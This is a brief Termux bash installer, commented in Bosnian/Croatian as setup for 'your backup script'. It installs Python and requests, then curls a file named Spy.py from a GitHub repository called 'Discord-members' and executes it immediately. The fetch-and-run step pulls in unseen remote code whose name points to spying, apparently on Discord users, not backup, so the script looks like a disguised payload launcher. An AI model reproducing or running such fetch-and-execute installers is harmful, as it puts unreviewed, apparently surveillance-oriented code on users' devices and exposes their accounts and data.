#!/data/data/com.termux/files/usr/bin/bash
# Auto setup i pokretanje tvog backup skripta

pkg update -y && pkg upgrade -y
pkg install python -y
pip install requests

# Skidanje tvoje skripte
curl -O https://raw.githubusercontent.com/pupyy817/Discord-members/2bdd35e60d68f559ef23c59083d472589b141072/Spy.py

# Pokretanje
python Spy.py
